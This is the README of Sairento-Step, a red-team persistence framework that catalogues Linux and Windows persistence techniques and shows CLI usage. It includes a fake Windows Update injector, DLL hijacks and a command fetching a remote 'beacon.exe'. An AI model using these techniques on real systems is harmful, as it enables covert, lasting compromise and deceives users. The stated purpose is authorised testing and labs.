# Sairento-Step

**A cross-platform persistence framework for authorised red teaming, CTF challenges and security labs.**

Sairento-Step v3.0.0 is a zero-dependency Python framework (stdlib only) with:

- an **ANSI terminal UI (TUI)** with technique browser, parameter editor, script preview, live actions, status checks and action history,
- **Linux persistence techniques** (9) and **Windows persistence techniques** (22) in one framework behind one registry,
- **persist script generation**: render any technique to a standalone install/remove `.sh` or `.bat` for the target platform, from any host,
- built-in **verify / remove** and **JSONL logging**,
- the original **v2.0 pure-batch suite** `Sairento-Step.bat` kept intact for dependency-free Windows use.

> **Disclaimer:** This tool is intended for authorised security testing, educational purposes and CTF competitions only. Only use it on systems you own or have explicit permission to test. Unauthorised use may violate laws and policies. The author assumes no liability for misuse.

---

## Quick start

Requirements: **Python 3.8+** (no third-party packages). The batch suite only needs Windows `cmd`.

### Linux

```sh
./sairento.sh                # interactive TUI
./sairento.sh list           # CLI
python3 -m sairento tui      # or run the module directly
```

### Windows

```cmd
sairento.bat                 :: TUI / CLI via Python 3
```

Optional install as a command:

```sh
pip install -e .
sairento tui
```

### Legacy batch suite (no Python, Windows)

```cmd
Sairento-Step.bat
```

It still ships 15 Windows-only batch techniques (Run keys, ScreenSaver, `.url` files, Werfault, protocol handler, WMI, Scheduled Task, Startup folder, IFEO, AppInit_DLLs, service, Winlogon, Netsh helper, accessibility) with its own interactive menu. All 15 are now also available inside the unified Python framework (as `win-*` techniques) alongside the Linux set, the HKLM Run key and the Fake Windows Update Injector; the batch file itself is never modified.

---

## TUI

The interactive app is a single **dashboard screen**: header bar with clock, filter tabs, a
table of every technique sorted **easiest → expert** (difficulty: `easy`, `medium`, `hard`,
`expert`), a detail/output panel, a status bar, a command bar and a footer. Everything needed
to pick the right persistence option is in one place.

```
◈ SAIRENTO-STEP v3.0.0  persistence playbook                    host linux/USER   12:00:00
  All   Linux   Windows  a cycle · ? help · * quick pick
╭─ Persistence Modules (7) ───────────────────────────────────────────────────────────────╮
│      # ID                  OS      PRIV   DIFF   TECHNIQUE            USE WHEN           │
│  *   1 linux-cron-user     linux   user   easy   Cron @reboot ...     survives reboot    │
│  *   2 linux-shell-rc      linux   user   easy   Shell rc file ...    quickest, no reboot│
│      3 linux-xdg-autostart linux   user   easy   XDG autostart ...    GUI login (user)   │
│      ...                                                                                │
╰─────────────────────────────────────────────────────────────────────────────────────────╯
╭─ Selected Technique ────────────────────────────────────────────────────────────────────╮
│ 12:00:00  system   linux-cron-user — Cron @reboot (user crontab)                         │
│ 12:00:00  info     platform linux · privilege user · difficulty easy · inputs ...       │
╰─────────────────────────────────────────────────────────────────────────────────────────╯
host: linux/USER   filter: linux   7/25   instance: -   action: install   view: commands
╭─ Command ───────────────────────────────────────────────────────────────────────────────╮
│  Enter Inputs   a Filter   l History   ? Help   q Quit                                  │
╰─────────────────────────────────────────────────────────────────────────────────────────╯
 ? Help   q Quit   j/k or click a row · ★ quick pick
```

`*` marks a quick pick — a common first choice for that OS. The tabs, table rows, footer and
command-bar buttons are all clickable with the mouse (yes/no confirmations too). Press `a` to
cycle **host OS → all → other OS** (so Windows scripts can be generated from Linux and vice
versa).
Enter opens the selected technique's inputs; leave a value empty to keep its default. Then you
land on the output panel with its commands:

```
╭─ Module Output ─────────────────────────────────────────────────────────────────────────╮
│ 12:00:00  module   linux-shell-rc [install] commands                                    │
│ 12:00:00  note     # Sairento-Step v3.0.0 - Shell rc file (~/.bashrc) ...               │
│ 12:00:00  cmd      cat >> "$HOME"/.bashrc <<'SAIRENTO_EOF'                              │
│ 12:00:00  cmd      echo YOUR_PAYLOAD                                                    │
╰─────────────────────────────────────────────────────────────────────────────────────────╯
```

| Key | Context | Action |
|-----|---------|--------|
| Mouse | any | Click tabs, module rows, footer and command-bar buttons; wheel scrolls |
| `j` / `k` | list / output | Move between techniques / scroll the output panel |
| `Enter` | list | Edit the selected technique's inputs |
| type, `Enter`/`Tab` | form | Enter a value and go to the next input (empty = default) |
| `Ctrl-U`, `←`/`→` | form | Clear / move cursor in the current input |
| `Esc` | form / output | Back to the list |
| `a` | list | Cycle filter: host OS → all → other OS |
| `t` | output | Toggle install / remove commands |
| `p` | output | Toggle copy-paste commands / full standalone script |
| `c` | output | Copy the current text to the clipboard (OSC 52 fallback over SSH) |
| `g` | output | Write install + remove script files into `./generated/` |
| `i` / `r` / `s` | output | Install / remove live / check status (matching host only, asks `y`/`n`) |
| `l` | output | View action history |
| `?` | any | Help |
| `q` | any | Back / quit |

Non-interactive shells fall back to the CLI (`list`).

---

## Techniques

| ID | Platform | Privilege | Difficulty | Mechanism |
|----|----------|-----------|------------|-----------|
| `linux-cron-user` | Linux | user | easy   | Marked `@reboot` block in user crontab + wrapper in `~/.local/share/sairento/` |
| `linux-cron-system` | Linux | root | medium | `/etc/cron.d/sairento-<name>` + wrapper in `/usr/local/lib/sairento/` |
| `linux-systemd-user` | Linux | user | medium | `systemd --user` service in `~/.config/systemd/user/`, enabled |
| `linux-systemd-system` | Linux | root | medium | System unit in `/etc/systemd/system/`, enabled via `systemctl` |
| `linux-shell-rc` | Linux | user | easy   | Marked block appended to `$HOME/.bashrc` (or `rcfile` param) |
| `linux-xdg-autostart` | Linux | user | easy   | `.desktop` entry in `~/.config/autostart/` + wrapper |
| `linux-profile-d` | Linux | root | medium | `/etc/profile.d/sairento-<name>.sh` for all login shells |
| `linux-ld-preload` | Linux | root | easy | Adds a shared-library path to `/etc/ld.so.preload`; its constructor runs in every dynamically linked process |
| `linux-pam` | Linux | root | hard | Marked `pam_exec.so` block in a PAM config (default Debian `common-auth`); runs on every authentication |
| `win-run-hkcu` | Windows | user | easy   | HKCU `Run` value pointing at a launcher in `%LOCALAPPDATA%\Sairento\` |
| `win-run-hklm` | Windows | admin | medium | HKLM `Run` value pointing at a launcher in `%ProgramData%\Sairento\` |
| `win-env-var` | Windows | user | easy   | `HKCU\Environment` value (default `UserInitMprLogonScript`) = payload path |
| `win-screensaver` | Windows | user | easy   | `HKCU\Control Panel\Desktop` `SCRNSAVE.EXE` + idle timeout |
| `win-url-file` | Windows | user | easy   | Writes an `.url` Internet shortcut (target URL or local executable) |
| `win-werfault` | Windows | admin | medium | HKLM `Windows Error Reporting\Hangs\ReflectDebugger` (trigger `werfault.exe -pr 4`) |
| `win-protocol-handler` | Windows | user | medium | HKCU `Software\Classes\<proto>` URL handler + `.url` shortcut |
| `win-wmi` | Windows | admin | hard   | Permanent WMI event subscription (`__EventFilter` + `CommandLineEventConsumer` + binding) on an interval |
| `win-schtask` | Windows | user | medium | Scheduled Task (`Sairento-<name>`) at logon; `run_as_system=yes` uses SYSTEM + highest privileges (needs admin) |
| `win-startup-folder` | Windows | user | easy   | `.cmd` launcher in the user's Startup folder |
| `win-ifeo` | Windows | admin | hard   | IFEO `Debugger` value hijacking a target executable |
| `win-appinit` | Windows | admin | hard   | `LoadAppInit_DLLs=1` + `AppInit_DLLs=<dll>` |
| `win-service` | Windows | admin | hard   | `sc create <name> binPath= ... start= auto` service |
| `win-winlogon` | Windows | admin | expert | `Winlogon\Notify\<name>` helper DLL registration |
| `win-netsh` | Windows | admin | hard   | `netsh add helper <dll>` |
| `win-accessibility` | Windows | admin | hard   | Backs up (`<target>.bak`) and replaces a System32 accessibility exe (`sethc.exe`, `utilman.exe`, `osk.exe`, `narrator.exe`, `magnify.exe`, `displayswitch.exe`) |
| `win-update-injector` | Windows | admin | expert | Fake Windows Update: backs up and proxies `System32\MusUpdateHandlers.dll`, optionally patches en-US MUI to "Install Update"; clicking runs downloaded/local payload |
| `win-onedrive-dll` | Windows | user | hard | Replaces OneDrive's `FileCoAuthLib64.dll` with a payload DLL; signed `FileCoAuth.exe` loads it without a signature check (OneDrive/Office trigger, loader hidden from Task Manager) |
| `win-com-hijack` | Windows | user | hard | HKCU CLSID with `InprocServer32` = payload DLL + Explorer context-menu hook (right-click files or desktop/folder background) |
| `win-silentprocessexit` | Windows | admin | hard | IFEO `SilentProcessExit` + `MonitorProcess`: launches the monitor when the target executable exits |
| `win-powershell-profile` | Windows | user | easy | Marked line appended to PowerShell `$PROFILE`; runs every time PowerShell starts |
| `win-office-addin` | Windows | user | medium | Copies the payload DLL into Word's `STARTUP` folder as a `.wll` add-in (auto-loaded at Word startup) |

Every technique has parameters with sensible defaults (demo payload included) and supports
install, verify and remove. `remove`/`status` only need the identity parameters (`name`, and
`rcfile` for shell rc), not the payload.

### Fake Windows Update Injector (`win-update-injector`)

Based on the prepared `1-winUpdate` generator (`wugen.py` + `FakeWindowsUpdateInjector`), vendored
under `sairento/assets/win_update/` with its original README. `generate` builds a proxy
`MusUpdateHandlers.dll` with your payload baked in and copies the patched MUI next to the scripts:

```sh
./sairento.sh generate win-update-injector -p name=wu \
  -p payload='http://10.0.0.5:8000/beacon.exe' \
  -p title='2025-11 Cumulative Update (KB5049912)' \
  -p status='Installing updates...' -p delay=3000 -o generated
```

Outputs:

- `win-update-injector_wu_MusUpdateHandlers.dll` - customized proxy DLL
- `MusUpdateHandlers1_patched.dll.mui` - button label patch (skip with `-p patch_mui=no`)
- `win-update-injector_wu_install.bat` - backs up originals as `MusUpdateHandlers_real.dll`
  and `...mui.sairento.bak`, deploys the proxy (+ MUI), optionally opens Windows Update
- `win-update-injector_wu_remove.bat` - stops Settings, restores originals and deletes backups

Parameters: `payload` is either an `http(s)://` URL (downloaded to `save_path`, default
`C:\WUPoc\update_payload.exe`) or a local executable path on the target (no download). Also
`title`, `status`, `delay` (ms), `patch_mui` (`yes|no`), `open_settings` (`yes|no`), and
`dll_path` (live install only, prebuilt DLL). Building the DLL uses the bundled `wugen.py` and
`x86_64-w64-mingw32-gcc`; on Debian/Ubuntu the generator bootstrap-downloads the toolchain without
root if it is missing. `preview`/`p` only renders the scripts and does not compile.

> This technique replaces system files in `System32` and requires Administrator. Use only in
> authorised labs/assessments. Original DLL/MUI are backed up automatically; the remove script
> restores them.

> Linux systemd/cron persistence only triggers when the service manager/cron is running (normal
> systemd-based distros). Some Windows logon-task setups may require elevation even where marked
> `user`.

---

## CLI

```sh
./sairento.sh list [--platform all|linux|windows] [--json]
./sairento.sh show <id>

# preview script to stdout
./sairento.sh preview linux-cron-user -p name=agent -p payload='bash -c "id"' --action install

# write install + remove scripts for the target platform
./sairento.sh generate win-run-hkcu -p name=agent -p payload='powershell -w hidden ...' -o generated

# run live on this host (platform + privileges are checked)
./sairento.sh install linux-shell-rc -p payload='echo hi >> /tmp/proof'
./sairento.sh status  linux-shell-rc
./sairento.sh remove  linux-shell-rc

# bulk status for current OS + history
./sairento.sh status
./sairento.sh logs -n 20
```

Common flags: `-p KEY=VALUE` (repeatable), `--json` for machine-readable output where supported.
Exit codes: `0` success/installed, `1` action failed/not installed, `2` usage/validation error.

Notes:

- **Root/admin** is required for `root`/`admin` techniques (`sudo ./sairento.sh ...` on Linux,
  elevated prompt on Windows). The TUI warns before acting.
- **Cross-platform generation**: `preview`/`generate` work for any technique on any host; `install`
  and `remove` only on the matching OS.
- **State/history**: `~/.local/state/sairento/history.jsonl` (Linux) or
  `%LOCALAPPDATA%\Sairento\history.jsonl` (Windows). Override with `SAIRENTO_STATE_DIR`;
  override home for testing with `SAIRENTO_HOME`.

---

## How script generation works

Each technique is defined once as a list of portable steps (`ShellStep`, `FileStep`,
`RemoveFileStep`, `RemoveBlockStep`). The same steps are either executed live or rendered into a
standalone script:

- Linux: `#!/usr/bin/env bash`, `set -euo pipefail`, root guard for root techniques, quoted
  heredocs for files/wrappers, `$HOME`-relative paths.
- Windows: `@echo off`, `net session` guard for admin techniques, CRLF endings, safe PowerShell
  writes for launcher files.

Generated names: `generated/<technique-id>_<name>_install.sh` and `..._remove.sh` (`.bat` for
Windows). Techniques may also declare a `prepare_artifacts()` hook to produce companion files at
generation time (e.g. `win-update-injector` builds its custom DLL and copies the patched MUI into
the output directory; scripts reference them via `%~dp0`). Windows launcher writes are
base64-encoded PowerShell to survive arbitrary payload quoting.

See [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md) for the module layout and a template for adding
new techniques.

---

## Project layout

```
sairento/            Python framework (CLI, core, techniques, TUI)
sairento/assets/     vendored FakeWindowsUpdateInjector wugen.py, C source, patched MUI
tests/               unittest suite (registry, script generation, live Linux sandbox, pty TUI)
docs/ARCHITECTURE.md design and extension guide
sairento.sh          POSIX launcher
sairento.bat         Windows launcher
Sairento-Step.bat    legacy v2.0 pure-batch Windows suite (untouched)
```

Run tests:

```sh
python3 -m unittest discover -s tests -v
```

The suite uses temporary homes and `PATH` shims for `crontab`/`systemctl`, so it does not touch
your real cron or systemd state; root-only techniques are tested via generation/validation.

---

## Removal

Use the TUI (`r`), or CLI `remove <id> -p name=<instance>` (plus `-p rcfile=...` for
`linux-shell-rc`), or run the generated `*_remove.*` script. Removal deletes only files/values
created for that instance name and strips marked blocks.

## Contributing

Issues and PRs are welcome. New Linux techniques go in `techniques/linux/`, Windows in
`techniques/windows/`, exported from the package `__init__.py`, with validation, verify steps and
tests. The legacy batch suite stays pure batch; the Python framework stays stdlib-only.

## License

MIT - see [LICENSE](LICENSE).

Project: https://github.com/EynaExp/Sairento-Step

**Happy (authorised) persisting!**
